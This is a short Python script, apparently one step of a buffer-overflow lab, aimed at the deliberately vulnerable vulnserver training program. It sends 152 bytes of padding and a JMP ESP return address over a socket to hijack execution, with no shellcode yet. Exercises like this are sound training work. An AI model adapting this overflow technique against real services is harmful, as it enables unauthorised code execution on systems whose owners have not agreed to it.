#!/usr/bin/python3
import socket

TARGET_IP   = '10.10.4.64'  # Your vulnserver IP
TARGET_PORT = 9999          # Your vulnserver Port

# UPDATE THIS after finding JMP ESP address
JMP_ESP = b"\x90\xFB\x14\x10"   # Example: 0x1002A013 → \x13\xA0\x02\x10
                                # Example: 0x0114FB90 → \x90\xFB\x14\x10
payload = b"A" * 152 + JMP_ESP  # 152 padding + JMP ESP

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET_IP, TARGET_PORT))
s.send(payload)
s.close()
print("JMP ESP sent - ESP points to buffer!")
